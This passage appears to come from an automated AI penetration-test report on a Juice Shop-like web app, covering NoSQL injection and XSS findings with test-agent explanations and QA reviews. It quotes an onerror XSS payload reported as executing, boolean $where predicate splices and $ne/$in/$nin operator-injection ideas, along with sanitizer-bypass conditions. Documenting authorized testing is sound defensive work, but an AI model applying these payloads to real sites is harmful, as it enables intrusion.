not-reviewed. 0 technical reviews and 0 correction rounds for this variant; the finding shares at most two rounds. QA does not assign the technical verdict.

```text
A confirmed verdict whose proof check passed is not reviewed (VER-046).
```

#### Evidence review

Not-reviewed after 0 of 2 correction rounds and 0 reviews. The review judges how the evidence is presented, not the verdict. No screenshot was shown to a model.

```text
Review not started: time.
```

</details>

<details>
<summary>T-013 · variant variant-002: test plan, the test agent's explanation, evidence review</summary>

**Test agent's explanation** (not proof)

```text
not tested: the finding was already confirmed through variant-001
```

</details>

<a id="details-t-031"></a>
<details>
<summary>T-031: test plan, the test agent's explanation, evidence review</summary>

**Test plan** (assumptions are not proof)

```yaml
- step: 4
  path: /rest/products/:id/reviews
  hypothesis: The product id path parameter is concatenated raw into a MongoDB $where JS predicate ('this.product
    == ' + id); when the id is not cast with Number(), an attacker-controlled boolean JS expression in id changes
    whether reviews for product 1 are returned.
```

**Test agent's explanation** (not proof)

```text
indicative, not proven: step 1 is not an answered request; cite only the experiments' requests (steps 5-14). Agent's claim: The route source (step 1) shows id is cast with Number(req.params.id) unless the noSqlCommandChallenge is active, in which case it is only truncated. Testing variant-001 with a boolean JS predicate spliced after the numeric id token ('1 && (629756===629756)' vs '1 && (629756===634150)') produced identical results for both true and false controls across two repeated pairs (steps 6,7,8,9 and 11,12,13,14): every variant returned an empty data array (length 30, body {"status":"success","data":[]}), identical to each other but different from the baseline id=1 (steps 5,10, length 395, nonempty reviews). This is the behavioral signature expected when Number('1 && (...)') evaluates to NaN, so the $where predicate becomes 'this.product == NaN' regardless of the injected boolean — i.e. the predicate is not being evaluated as attacker-controlled JavaScript; the id is being coerced to NaN by Number(), consistent with the noSqlCommandChallenge being inactive in this running instance. True and false controls do not split into two stable classes; they answer alike, which per the proof rules supports a negative verdict. I attempted a second declared context (plain non-numeric id 'abc') to further corroborate the Number()-casting hypothesis but the controller refused it since it was not part of the accepted plan's generated control set, and the remaining budget does not permit declaring and running a second full plan. The available evidence (identical true/false responses on the one tested context, differing from baseline) is sufficient to show the injection is not currently exploitable under the active configuration, though the config path (challenge on/off) could not be independently confirmed via check_prerequisite since no recorded runtime text establishes it.
```

**Other observations** (not verified)

```text
Baseline id=1 returns 2 reviews (395 bytes); all boolean-predicate variants (true and false) return an empty array (30 bytes), identical to each other, consistent with Number(id)=NaN casting rather than JS predicate evaluation.
Source at showProductReviews.ts:31 shows Number() casting is applied unless noSqlCommandChallenge is enabled; truncation-only path was not independently confirmed as active at runtime.
Prerequisite read: GET /rest/products/1/reviews, a request this finding's test needed but the assessment does not name (VER-047).
Experiment without proof: the true predicates produced an empty observation; choose a signal present when the condition holds
```

#### Technical QA

needs-attention. 2 technical reviews and 1 correction rounds for this variant; the finding shares at most two rounds. QA does not assign the technical verdict.

```text
Technical objections remain; correction rounds or test steps are exhausted.
QA interpretation from review 1. Step 5 (observed). Baseline id=1 returns 395 bytes with two reviews for product 1, establishing a working non-empty baseline response for a valid numeric id.
QA interpretation from review 1. Step 6 (observed). True boolean predicate '1 && (629756===629756)' returns 30 bytes with an empty data array.
QA interpretation from review 1. Step 7 (observed). False boolean predicate '1 && (629756===634150)' returns the identical 30-byte empty data array as the true predicate in step 6, with the pair reproduced again in steps 11-14.
QA interpretation from review 1. Step 15 (open). The experiment tool flagged the chosen observation signal as unsuitable because both true and false predicates produced an empty result, and recommended either revising the observation, replanning with a corrected template/second context, or submitting a verdict the evidence supports; this second-context step has not yet been completed.
QA interpretation from review 2. Step 5 (observed). Baseline id=1 returns a nonempty reviews array (length 395), establishing the control functions correctly reach the $where query path for a numeric id.
QA interpretation from review 2. Step 6 (observed). True-predicate variant '1 && (629756===629756)' returns an empty array (length 30), identical in content/hash to the false-predicate variant at step 7, indicating no behavioral split under this single injected context.
QA interpretation from review 2. Step 16 (open). A second context attempt (plain non-numeric id 'abc') was refused by the controller as outside the accepted plan's control set, leaving the two-declared-context requirement for a negative verdict unmet.
QA interpretation from review 2. Step 17 (open). check_prerequisite call attempting to establish whether true/false responses differ (confirming predicate evaluation) was rejected on schema grounds and not retried, leaving the challenge-active/inactive runtime state unconfirmed independently of behavioral inference.

Only one declared context (a bare boolean predicate spliced after the numeric id token, e.g. '1 && (629756===629756)') was tested across steps 5-14. Both true and false variants collapsed to an identical empty array, differing from the numeric baseline. Per the proof contract, a negative/inconclusive verdict citing 'not reproducible' needs true/false controls that answer alike in at least two declared contexts on the same input before it can be treated as conclusive of non-exploitability rather than a single failed splice shape.
Follow-up question: Within the one remaining test step, can you declare and run a second context variant on id (e.g. a template that does not rely on Number() coercion succeeding, such as a quoted-string-style predicate or one that avoids leading characters Number() would reject) to see if it also collapses identically, satisfying the two-context requirement?

The rationale attributes the identical empty responses to Number(req.params.id) producing NaN (i.e., the noSqlCommandChallenge being inactive) but this was inferred solely from response symmetry, not confirmed via check_prerequisite or any runtime-state read. The source itself (step 1, a read_source call, not an answered request) was explicitly excluded from citation by the proof contract, so the config-path claim rests on inference only.
Follow-up question: Is there any permitted check_prerequisite call or disclosure route available within the remaining budget that can establish whether noSqlCommandChallenge is active in this instance, rather than relying purely on the behavioral inference from the identical true/false results?
```

#### Evidence review

Not-reviewed after 0 of 2 correction rounds and 0 reviews. The review judges how the evidence is presented, not the verdict. No screenshot was shown to a model.

```text
Review not started: no confirmed variant to present.
```

</details>

<a id="details-t-032"></a>
<details>
<summary>T-032: test plan, the test agent's explanation, evidence review</summary>

**Test agent's explanation** (not proof)

```text
Source confirms id is spliced into a $where JS predicate without sanitization when the challenge flag is off (step 1), and route mapping is confirmed (step 5). A harmless marker request returned a normal single-record response (step 7), and admin-1's own order-history listing was fetched only as prerequisite evidence to obtain a legitimate orderId (step 10). However, the required plan_test for boolean/js_predicate_template proof was rejected twice for missing arguments (steps 9, 11) and the run's decision budget was exhausted before a corrected plan with a valid observation pointer could be submitted and its generated true/false controls executed. No behavioural-difference proof (true vs false predicate split) was actually run against the target, so the injection primitive is not demonstrated at runtime despite supportive static evidence.
```

**Other observations** (not verified)

```text
routes/trackOrder.ts:18 interpolates req.params.id directly into a MongoDB $where string predicate without parameterization when the reflectedXssChallenge flag is off
A baseline request with a benign marker-containing id returned a normal single order placeholder (step 7), confirming the endpoint is reachable unauthenticated
admin-1's order-history was read only to obtain a legitimate seeded orderId for use as a baseline in a planned js_predicate_template boolean test (step 10)
The plan_test tool twice rejected the js_predicate_template boolean plan for missing a required observation argument (pointer/text), and no further planning attempt was possible within the remaining decision budget
Prerequisite read: GET /rest/order-history, a request this finding's test needed but the assessment does not name (VER-047).
```

#### Technical QA

needs-attention. 1 technical reviews and 0 correction rounds for this variant; the finding shares at most two rounds. QA does not assign the technical verdict.

```text
Technical objections remain; correction rounds or test steps are exhausted.
QA interpretation from review 1. Step 1 (observed). Source confirms id is spliced unsanitized into a $where JS string predicate when the reflectedXssChallenge flag is on, with only truncation applied in that branch.
QA interpretation from review 1. Step 5 (observed). Route registration confirmed: GET /rest/track-order/:id maps to trackOrder() handler, establishing reachability of the evidenced code path.
QA interpretation from review 1. Step 9 (open). plan_test for a boolean/js_predicate_template proof was rejected for invalid arguments; no true/false predicate pair was sent to the target, leaving the core injection claim unverified at runtime.
QA interpretation from review 1. Step 11 (open). Second plan_test attempt was rejected for missing an observation pointer/text declaration; budget was exhausted before a corrected, executable boolean test could be run.

The two plan_test calls (steps 9 and 11) were both rejected for argument errors before any boolean true/false injection pair was actually executed against the target. No request pair demonstrating a behavioral difference via the $where splice was sent. Step 7's response only shows baseline behavior with no injected quote, so it does not itself test the hypothesis.
Follow-up question: Can a corrected plan_test call with a valid js_predicate_template and a proper observation pointer/text be submitted to run the true/false predicate pair against /rest/track-order/:id using the legitimate orderId from step 10, before budget exhaustion?

Runtime reachability of the vulnerable unsanitized branch depends on whether challenges.reflectedXssChallenge is enabled; this was listed as an unknown in verification_context and never resolved by any observed step.
Follow-up question: Can a source/config read confirm whether the reflectedXssChallenge flag is active in this run, since that determines whether the sanitizing filter or only truncation applies to the id parameter?
```

#### Evidence review

Not-reviewed after 0 of 2 correction rounds and 0 reviews. The review judges how the evidence is presented, not the verdict. No screenshot was shown to a model.

```text
Review not started: no confirmed variant to present.
```

</details>

<a id="details-t-091"></a>
<details>
<summary>T-091: test plan, the test agent's explanation, evidence review</summary>

**Test plan** (assumptions are not proof)

```yaml
- step: 6
  path: /rest/products/reviews
  hypothesis: The id field in POST /rest/products/reviews is used directly as a MongoDB _id filter; control-character
    probe checks for engine errors.
- step: 12
  path: /rest/products/reviews
  hypothesis: The id field in POST /rest/products/reviews is passed directly as the _id filter to MongoDB without
    sanitization, so a NoSQL operator document (e.g. $ne) can be injected to match an arbitrary review instead of
    an exact _id string, demonstrating operator injection.
```

**Test agent's explanation** (not proof)

```text
Source at routes/likeProductReviews.ts:35 shows id from req.body passed directly as the Mongo _id filter to findOne/update without sanitization, consistent with an operator-injection pattern. The control-character probe (steps 7-10) showed a status differential (400 for unbalanced $regex vs 404 for balanced) but the engine_error flag never fired, so it did not confirm per the tool's own criterion. The subsequent boolean/operator_challenge plan (step 12) was accepted and generated $in/$nin candidate controls, but every attempt to send the generated baseline control was refused under VER-014 because the write lacked the required marker value, and the controller's write-control budget for this plan was exhausted after two refused attempts (steps 13, 15) without ever transmitting the planned operator payloads. No successful behavioural-difference request pair was obtained, so the boolean split required for proof was never produced. Budget (1 remaining decision) does not allow a further plan revision that could embed the marker inside an array value as QA suggested, since control attempts for this plan are exhausted and resubmitting the same plan would repeat a failed attempt. The 400/404 status differential from the error probe is a status change only, not a validated engine_error, and per policy a status change alone cannot prove injection outside the sql_marker/auth_artifact forms, which do not apply here.
```

**Other observations** (not verified)

```text
Source confirms id is used unsanitized as Mongo _id filter in findOne and update calls (likeProductReviews.ts:35).
Error probe showed 400 vs 404 status differential between unbalanced and balanced $regex objects but no engine_error flag.
Generated write controls for the $in/$nin boolean plan could not be sent: VER-014 refused the baseline write for lacking the marker, and the write-control budget (one attempt pair) was exhausted without a successful transmission.
Prerequisite read: GET /rest/products/1/reviews, a request this finding's test needed but the assessment does not name (VER-047).
Experiment without proof: no syntax-breaking metacharacter raised a backend engine error; a generic failure or a validation message is not proof
Experiment without proof: the controls stopped at step 13, where control 'baseline #1' got no answer
Experiment without proof: the controls stopped at step 15, where control 'baseline #1' got no answer
```

#### Technical QA

clear. 2 technical reviews and 1 correction rounds for this variant; the finding shares at most two rounds. QA does not assign the technical verdict.

```text
No unresolved technical objections in the reviewed attempts.
QA interpretation from review 1. Step 11 (observed). Error-probe recorded status 400 for unbalanced $regex and 404 for balanced $regex across repeated pairs (steps 7-10); engine_error flag false, body withheld, but status differential captured.
QA interpretation from review 1. Step 13 (open). Planned $in/$nin operator controls from step 12 were never sent; executed body was plain baseline id string, so the boolean confirmation test was not genuinely attempted before VER-014 refused it.
QA interpretation from review 1. Step 15 (open). Retry repeated the same non-operator payload, again hitting VER-014, exhausting retry budget without transmitting the designed candidates.
QA interpretation from review 2. Step 1 (observed). Source confirms req.body.id flows unsanitized into the Mongo _id filter for findOne and update, matching the injection-prone pattern described in the finding.
QA interpretation from review 2. Step 10 (observed). Unbalanced vs balanced $regex payloads produced a 400 vs 404 status split, but the tool's engine_error flag never fired, so this alone does not meet the proof bar for an engine-level injection confirmation.
QA interpretation from review 2. Step 15 (observed). The planned $in/$nin operator payloads from step 12 were never actually transmitted; both attempted writes sent a plain string id and were refused by the marker-tracking control (VER-014), exhausting the write budget before a boolean split could be attempted.
```

#### Evidence review

Not-reviewed after 0 of 2 correction rounds and 0 reviews. The review judges how the evidence is presented, not the verdict. No screenshot was shown to a model.

```text
Review not started: no confirmed variant to present.
```

</details>

<a id="details-t-038"></a>
<details>
<summary>T-038: test plan, the test agent's explanation, evidence review</summary>

**Test agent's explanation** (not proof)

```text
The q query parameter on the Angular SPA search route is bound via DomSanitizer.bypassSecurityTrustHtml to innerHTML without sanitization. A payload containing <img src=x onerror=alert(...)> was navigated to in the proof browser and the onerror handler executed, firing the alert with the required marker value, confirming DOM XSS.
```

**Other observations** (not verified)

```text
Some unrelated websocket/continue-code requests timed out during the check; not related to the XSS proof.
```

#### Technical QA

not-reviewed. 0 technical reviews and 0 correction rounds for this variant; the finding shares at most two rounds. QA does not assign the technical verdict.

```text
A confirmed verdict whose proof check passed is not reviewed (VER-046).
```

#### Evidence review

Needs-attention after 1 of 2 correction rounds and 2 reviews. The review judges how the evidence is presented, not the verdict. Screenshots a model reviewed: `evidence/T-038-1c48c1664c7cef78-dom-xss-http-2.png`.

```text
Repeated issues without improvement; correction loop stopped.

Open issues:
- The composed HTTP image never shows the payload URL (the fragment /#/search?q=<img onerror=...>) or the marker value.
- The response excerpt is two bare 'HTTP/1.1 200 OK' status lines with only the content-type header between them.
- The 'Why this proves it' text says the browser showed a dialog with the random marker.
```

</details>

<a id="details-t-040"></a>
<details>
<summary>T-040: test plan, the test agent's explanation, evidence review</summary>

**Test agent's explanation** (not proof)

```text
Navigating to /#/search?q=<img src=x onerror=alert(...)> executed the injected script in the main frame of the application origin, with the alert dialog containing the required marker value, confirming the q parameter is rendered as trusted HTML (innerHTML sink) without sanitization.
```

**Other observations** (not verified)

```text
Some unrelated websocket/continue-code requests timed out during the check; these are incidental background noise and not part of the XSS proof.
```

#### Technical QA

not-reviewed. 0 technical reviews and 0 correction rounds for this variant; the finding shares at most two rounds. QA does not assign the technical verdict.

```text
A confirmed verdict whose proof check passed is not reviewed (VER-046).
```

#### Evidence review

Stopped after 1 of 2 correction rounds and 1 reviews. The review judges how the evidence is presented, not the verdict. Screenshots a model reviewed: `evidence/T-040-bc1c1d1380921e85-search-query-parameter-rendered-as-trusted-html-http-1.png`.

```text
Evidence review stopped: missing recorded quote.

Open issues:
- The step shows only 'GET / HTTP/1.1' and the 200 response.
- The step 1 excerpt shows only the root document's headers and HTML head.
- There is no comparison with a benign q value or a baseline.
```

</details>

<a id="details-t-035"></a>
<details>
<summary>T-035: test plan, the test agent's explanation, evidence review</summary>

**Test agent's explanation** (not proof)

```text
The source confirms the sink: about.component.ts:120 concatenates feedback comment into HTML and calls bypassSecurityTrustHtml before binding via [innerHTML], consistent with a stored DOM XSS if a feedback containing a script payload is accepted by the API. However, the controller rejected both the literal server.ts-registered route (POST /api/Feedbacks) and the frontend service's actual call path (POST /api/Feedbacks/) as not matching this finding's declared routes/evidence, despite both being read directly from source in this session (server.ts line 432 registration, feedback.service.ts save() method). Without an accepted route to submit a feedback payload, the write that would deliver the stored XSS could not be sent, and therefore the About page could not be loaded via browser_check to observe payload execution. No alert was triggered; no execution was observed.
```

**Other observations** (not verified)

```text
Sink confirmed in source: frontend/src/app/about/about.component.ts:120 uses DomSanitizer.bypassSecurityTrustHtml on a string-concatenated feedback comment bound via [innerHTML].
Server route POST /api/Feedbacks (server.ts:432) and frontend FeedbackService.save() posting to '/api/Feedbacks/' were both read from source but refused as out-of-scope derive_request/http_request targets by the controller, preventing a feedback submission carrying the required marker.
A CAPTCHA prerequisite (GET /rest/captcha) was fetched successfully but could not be used because the POST itself was refused.
No payload was ever sent that joined the two marker parts; no browser_check was performed since there was no successful write or page to render.
Prerequisite read: GET /rest/captcha, a request this finding's test needed but the assessment does not name (VER-047).
```

#### Technical QA

clear. 1 technical reviews and 0 correction rounds for this variant; the finding shares at most two rounds. QA does not assign the technical verdict.

```text
No unresolved technical objections in the reviewed attempts.
QA interpretation from review 1. Step 7 (observed). Attempt to POST /api/Feedbacks with a marker payload in the comment field was refused by the harness as having no matching route for this finding, confirming no write path is authorized to deliver the stored payload.
QA interpretation from review 1. Step 8 (open). derive_request for POST /api/Feedbacks (from server.ts route registration) was refused as not being recorded finding evidence, leaving the actual submission endpoint unreachable within this variant's granted scope.
QA interpretation from review 1. Step 10 (open). derive_request for POST /api/Feedbacks/ (the exact path used by feedback.service.ts save()) was likewise refused, so no sanctioned route exists in this variant to place a payload for the About page to render and for browser_check to observe execution.
```

#### Evidence review

Not-reviewed after 0 of 2 correction rounds and 0 reviews. The review judges how the evidence is presented, not the verdict. No screenshot was shown to a model.

```text
Review not started: no confirmed variant to present.
```

</details>

<a id="details-t-036"></a>
<details>
<summary>T-036: test plan, the test agent's explanation, evidence review</summary>

**Test agent's explanation** (not proof)

```text
Source review confirms feedback.comment passes through a sanitizer whose active branch depends on challenge-flag state (security.sanitizeHtml vs security.sanitizeSecure in models/feedback.ts), and the admin UI binds comment/email via innerHTML per the finding. However, no POST /api/Feedbacks carrying the required marker payload was sent, and no browser_check against the administration page as admin-1 was performed to observe actual script execution. Without a browser_check showing the alert executing, XSS cannot be confirmed per the proof rules (proof: browser-execution required). The budget was exhausted (remaining_decisions=1) before an end-to-end write+browser_check could be completed, so the finding is inconclusive rather than confirmed or refuted.
```

**Other observations** (not verified)

```text
models/feedback.ts comment setter branches on isChallengeEnabled(persistedXssFeedbackChallenge): sanitizeHtml (strict, tag-stripping) vs sanitizeSecure; which branch is live in the running target's default config was not independently verified at runtime.
No live POST /api/Feedbacks with the finding's marker was attempted; no browser_check of /#/administration as admin-1 was performed.
CAPTCHA prerequisite (/rest/captcha) was fetched successfully (step 7) but not consumed in a feedback submission before budget ran out.
Prerequisite read: GET /rest/captcha, a request this finding's test needed but the assessment does not name (VER-047).
```

#### Technical QA

needs-attention. 2 technical reviews and 1 correction rounds for this variant; the finding shares at most two rounds. QA does not assign the technical verdict.

```text
Technical objections remain; correction rounds or test steps are exhausted.
QA interpretation from review 1. Step 9 (observed). models/feedback.ts shows the comment setter applies either security.sanitizeHtml (strict, strips script tags per unit tests) or security.sanitizeSecure depending on isChallengeEnabled(persistedXssFeedbackChallenge), establishing server-side sanitization exists on at least one path at write time.
QA interpretation from review 1. Step 10 (open). Content of the sanitizeSecure branch and which branch is active in the running target's current configuration were not read or tested, leaving sanitization behavior against an event-handler payload unverified; no live POST+browser_check confirmation was attempted despite remaining budget.
QA interpretation from review 2. Step 9 (observed). models/feedback.ts shows the comment setter branches between security.sanitizeHtml (if persistedXssFeedbackChallenge is enabled) and security.sanitizeSecure (otherwise), establishing server-side sanitization exists but is configuration-dependent.
QA interpretation from review 2. Step 10 (open). search_source confirmed sanitizeHtml is unit-tested to strip <script> tags, but did not locate or read sanitizeSecure, leaving open whether the alternate (likely active) branch strips event-handler attributes needed for a working XSS payload.
QA interpretation from review 2. Step 7 (observed). A captcha challenge was fetched, establishing the POST /api/Feedbacks CAPTCHA prerequisite is solvable, but no feedback submission with a payload or browser_check was ever attempted afterward.

No browser_check was ever run against the administration page to observe a marker payload executing in an admin session. The investigation stayed at source review only. Per the proof_contract, confirmation requires observing marker execution on the evidenced route; a source read alone cannot confirm or refute. The inconclusive verdict is correct given no execution attempt was made, but should be framed as untested rather than as a reasoned conclusion from sanitizer source logic alone.
Follow-up question: Was a POST /api/Feedbacks (with valid captcha, as fetched in step 7) ever attempted with an HTML/event-handler payload, followed by a browser_check as admin-1 on #/administration, before budget ran out? If not, report the result as untested rather than inferred from source.

The rationale cites security.sanitizeHtml as tested-safe, but the active branch is gated by isChallengeEnabled(persistedXssFeedbackChallenge); the alternate branch calls security.sanitizeSecure, whose implementation was never read. Without knowing which branch is active by default and whether sanitizeSecure strips event-handler attributes (onerror/onload) versus only script tags, the claim that the sink is effectively unreachable with a working payload is unsupported by the evidence actually gathered.
Follow-up question: Can lib/insecurity.ts's sanitizeSecure function be read, and can the running target's challenge-flag state for persistedXssFeedbackChallenge be checked, to determine which sanitizer branch processes feedback.comment at runtime?
```

#### Evidence review

Not-reviewed after 0 of 2 correction rounds and 0 reviews. The review judges how the evidence is presented, not the verdict. No screenshot was shown to a model.

```text
Review not started: no confirmed variant to present.
```

</details>

<a id="details-t-037"></a>
<details>
<summary>T-037: test plan, the test agent's explanation, evidence review</summary>

**Test agent's explanation** (not proof)

```text
The finding concerns document.write of userData (username/email/memories/orders/reviews) returned by POST /rest/user/data-export. To prove DOM XSS we needed to store a script payload carrying the marker in a field the server reflects unescaped (e.g. username, memory caption) and then trigger the export, then browser_check the recorded write response. Source review (steps 1-10) confirmed the sink and the server route composing userData, but no evidenced route/input was found within the remaining budget to set a reflected field (e.g. username) with the required marker without naming another account's data or exceeding the declared finding routes - the attempted /profile update request was refused as not matching the finding's declared routes/evidence. No payload was ever sent, and no browser_check was performed, so execution of the marker expression was never observed.
```

**Other observations** (not verified)

```text
Sink confirmed at data-export.component.ts:72 (window.open().document.write(this.userData)) and server-side composition in routes/dataExport.ts, but no evidenced write path was available within budget to inject the marker into userData fields for a browser-executed proof.
```

#### Technical QA

needs-attention. 1 technical reviews and 0 correction rounds for this variant; the finding shares at most two rounds. QA does not assign the technical verdict.

```text
Technical objections remain; correction rounds or test steps are exhausted.
QA interpretation from review 1. Step 11 (open). The only live test attempt targeted /profile, a route not declared for this finding, and was refused by the proof contract's route restriction. No request was ever sent to the finding's actual trigger route (/rest/user/data-export), and no browser_check was performed, so execution of the marker was never observed.
QA interpretation from review 1. Step 4 (observed). Server-side route composing userData (routes/dataExport.ts) confirmed to include username, memory.caption, and review.message fields directly from stored data, with only email passing through a vowel-substitution transform; this establishes the candidate injection points but not whether they are escaped before being returned.

No attempt was made to reach the actual sink: the test agent never called POST /rest/user/data-export (the route that builds userData and triggers document.write client-side) with an account whose reflected field (username, memory caption, or review message) contains the marker. Instead it tried an out-of-scope /profile route and stopped after a single refusal. The declared route for this finding is /rest/user/data-export, which source review in step 3-4 confirmed is reachable without any route restriction issue noted.
Follow-up question: Can you check whether any evidenced, in-scope route lets an authenticated account set its own username, memory caption, or review message (fields later reflected into userData), then call POST /rest/user/data-export and browser_check the resulting document.write output for marker execution?

The investigation stopped after exactly one rejected request (step 11) to an unrelated route, despite step 3-4 source already identifying three candidate reflected fields (username, memory.caption, review.message) and existing account-creation/update routes likely available via registration or other in-scope endpoints. No alternative in-scope input route (e.g., registration with a malicious username, or the memory/review submission endpoints already referenced elsewhere in the codebase) was explored before declaring inconclusive.
Follow-up question: Were any in-scope routes for registering an account with a chosen username, or for submitting a memory caption or product review, found and evidenced for this finding? If so, could one be used to seed the marker and then trigger /rest/user/data-export?

The server-side composition (step 3-4) shows email is passed through a vowel-substitution transform before being used for order/review lookups, but username and memory caption appear to flow through untransformed into userData. This was not verified against an actual stored value to confirm the server does not HTML-escape these fields before responding, which is the core premise of the finding (the brief explicitly states 'the server's escaping of userData was not read').
Follow-up question: Does source review of routes/dataExport.ts or models/user.ts and models/memory.ts show any escaping/sanitization applied to username or memory.caption before they are embedded in the JSON response, confirming the premise that the server returns these fields unescaped?
```

#### Evidence review

Not-reviewed after 0 of 2 correction rounds and 0 reviews. The review judges how the evidence is presented, not the verdict. No screenshot was shown to a model.

```text
Review not started: no confirmed variant to present.
```

</details>

<a id="details-t-039"></a>
<details>
<summary>T-039: test plan, the test agent's explanation, evidence review</summary>

**Test agent's explanation** (not proof)

```text
The finding states the write path and server-side sanitization for product descriptions were not shown. Source review confirms the PUT /api/Products/:id route is commented out (disabled) in server.ts, and POST /api/Products requires authorization but is not an evidenced route tied to this finding's description-update flow; attempting it was refused by the controller as outside the finding's declared/evidenced routes. No GET page renders attacker-controlled description content reachable via an evidenced write, and no server-side sanitization behavior could be checked. Without an evidenced, permitted write path to alter a product description, the bypassSecurityTrustHtml sink at search-result.component.ts:113 could not be exercised end-to-end, so no browser_check proof of payload execution could be obtained.
```

**Other observations** (not verified)

```text
server.ts shows PUT /api/Products/:id is commented out, and POST /api/Products requires isAuthorized() but its relationship to editing an existing product's description was not evidenced in served source for this finding.
The attempted POST /api/Products write was refused by the controller as not matching the finding's declared or evidenced routes.
Prerequisite read: GET /rest/products/search, a request this finding's test needed but the assessment does not name (VER-047).
```

#### Technical QA

clear. 1 technical reviews and 0 correction rounds for this variant; the finding shares at most two rounds. QA does not assign the technical verdict.

```text
No unresolved technical objections in the reviewed attempts.
QA interpretation from review 1. Step 3 (observed). server.ts shows the only write route capable of altering an existing product's description, PUT /api/Products/:id, is commented out/disabled, and DELETE is denyAll; no enabled update route for product descriptions is evidenced.
QA interpretation from review 1. Step 9 (observed). An attempt to use POST /api/Products to inject a payload into description was refused by the controller because that route is not declared/evidenced for this finding (route_ids empty in both instances), confirming no permitted write path was available to exercise the sink.
QA interpretation from review 1. Step 6 (observed). GET /rest/products/search confirms descriptions are served as plain strings from existing seed data, with no attacker-controlled content present, consistent with the absence of an evidenced write path.
```

#### Evidence review

Not-reviewed after 0 of 2 correction rounds and 0 reviews. The review judges how the evidence is presented, not the verdict. No screenshot was shown to a model.

```text
Review not started: no confirmed variant to present.
```

</details>

<a id="details-t-093"></a>
<details>
<summary>T-093: test plan, the test agent's explanation, evidence review</summary>

**Test agent's explanation** (not proof)

```text
The sink at last-login-ip.component.ts:40 uses bypassSecurityTrustHtml on payload.data.lastLoginIp from the decoded JWT, which would execute injected HTML/script if the stored value contains markup. However, the server-side route that populates this value (routes/saveLoginIp.ts) passes the attacker-influenced header through security.sanitizeSecure(), which recursively strips HTML tags via sanitizeHtml before persisting it, unless the httpHeaderXssChallenge feature flag is enabled (an internal challenge-mode bypass unrelated to the attacker path). No tool here can set a custom request header (true-client-ip) to attempt the injection, and check_prerequisite only accepts conditions tied to recorded runtime steps, not source analysis, so the challenge-flag state could not be confirmed either way. Without the ability to (a) set the custom header that controls lastLoginIp server-side, or (b) confirm the httpHeaderXssChallenge flag state, the attacker-controlled path into the sink cannot be exercised or ruled out with the available tooling. No request carrying the marker was sent, and no browser_check executed the payload, so confirmation is not possible; but the control (sanitizeSecure stripping HTML) also was not empirically bypassed, so a negative verdict is not established either.
```

**Other observations** (not verified)

```text
Sink at last-login-ip.component.ts:40 bypasses Angular sanitization via bypassSecurityTrustHtml on a JWT claim.
Server-side routes/saveLoginIp.ts sanitizes the true-client-ip header value via sanitizeSecure() before storing as lastLoginIp, unless httpHeaderXssChallenge is enabled.
Tooling available in this session cannot set custom HTTP headers (e.g., true-client-ip) required to attempt the injection at its origin.
check_prerequisite cannot evaluate the httpHeaderXssChallenge flag state since it requires a recorded runtime step, and no such step exists.
GET /rest/saveLoginIp was refused as out of scope for this finding's declared routes/prerequisite rules.
```

#### Technical QA

clear. 2 technical reviews and 1 correction rounds for this variant; the finding shares at most two rounds. QA does not assign the technical verdict.

```text
No unresolved technical objections in the reviewed attempts.
QA interpretation from review 1. Step 3 (observed). routes/saveLoginIp.ts shows true-client-ip header is used raw only when challenges.httpHeaderXssChallenge is enabled; otherwise security.sanitizeSecure() is applied before storage.
QA interpretation from review 1. Step 5 (open). lib/insecurity.ts confirms sanitizeSecure recursively strips HTML via sanitizeHtmlLib, but the test did not check whether httpHeaderXssChallenge is enabled in the active configuration, leaving the actual reachability of the unsanitized path unresolved.
QA interpretation from review 2. Step 1 (observed). Sink confirmed: lastLoginIp from decoded JWT is passed to bypassSecurityTrustHtml, bypassing Angular sanitization.
QA interpretation from review 2. Step 3 (observed). saveLoginIp.ts reads true-client-ip header; if httpHeaderXssChallenge is not enabled, the value is passed through sanitizeSecure before persisting, which would strip injected markup.
QA interpretation from review 2. Step 5 (observed). sanitizeSecure recursively strips HTML via sanitizeHtml, blocking the control-bypass path unless the challenge flag is enabled.
QA interpretation from review 2. Step 9 (open). The http_request attempt to reach saveLoginIp with a controlled header was refused as out of route scope, and no check_prerequisite call could establish the httpHeaderXssChallenge flag state, leaving attacker-controlled reachability of the sink unresolved.
```

#### Evidence review

Not-reviewed after 0 of 2 correction rounds and 0 reviews. The review judges how the evidence is presented, not the verdict. No screenshot was shown to a model.

```text
Review not started: no confirmed variant to present.
```

</details>

<a id="details-t-094"></a>
<details>
<summary>T-094: test plan, the test agent's explanation, evidence review</summary>

**Test agent's explanation** (not proof)

```text
Claude CLI call failed: model_refused (cyber, exit 1)
```

#### Technical QA

needs-attention. 2 technical reviews and 1 correction rounds for this variant; the finding shares at most two rounds. QA does not assign the technical verdict.

```text
Technical objections remain; correction rounds or test steps are exhausted.

The recorded result stems from a refused model call. No test step reached the tracking route, the server-side handling of the id parameter, or the innerHtml sink. No marker was generated and no browser_check ran. The proposed inconclusive verdict is not backed by any actual attempt against this variant.
Follow-up question: Can you use read_source/find_source to read the server handler that returns orderId for a tracked id, and the component code around line 49, to establish whether the id value is echoed back unmodified?

The proof contract requires browser_check to observe execution of a generated marker on the evidenced route; a source read alone cannot confirm this CWE-79 finding. No such attempt has been recorded yet.
Follow-up question: Can you load the tracking route in browser_check with a generated harmless marker as the id value and record whether the marker executes in the DOM?

If the server looks up a stored order rather than echoing the raw id (e.g., validates/maps the id to a fixed record), the innerHtml sink would not be attacker-reachable via this route, which would be a valid negative result rather than inconclusive.
Follow-up question: Does the server response's orderId field vary with or reflect the raw id query value, or is it always drawn from a fixed/validated server-side record regardless of injected characters?
```

#### Evidence review

Not-reviewed after 0 of 2 correction rounds and 0 reviews. The review judges how the evidence is presented, not the verdict. No screenshot was shown to a model.

```text
Review not started: no confirmed variant to present.
```

</details>

<a id="details-t-095"></a>
<details>
<summary>T-095: test plan, the test agent's explanation, evidence review</summary>

**Test agent's explanation** (not proof)

```text
The finding concerns models/product.ts:54 where the description setter skips sanitization when restfulXssChallenge is enabled. Source review confirms the setter behavior and that /api/Products POST is registered with security.isAuthorized() in server.ts:399. However, repeated attempts to send the write (POST /api/Products with a description payload) were refused by the controller as having no matching route for this finding's declared resources, and derive_request was also refused because a source search (not a declaring route read with proper form/link evidence) was not accepted as sufficient evidence for this specific write path. Without an accepted write to /api/Products, the payload could never be stored, and without stored content there is no page to browser_check for execution. No alert executed in any browser_check because none could be attempted. The render sink (where product descriptions are displayed, e.g. search results page using bypassSecurityTrustHtml) was identified in frontend source but was never reached with injected content. Therefore neither storage nor execution of the required marker expression was demonstrated at runtime.
```

**Other observations** (not verified)

```text
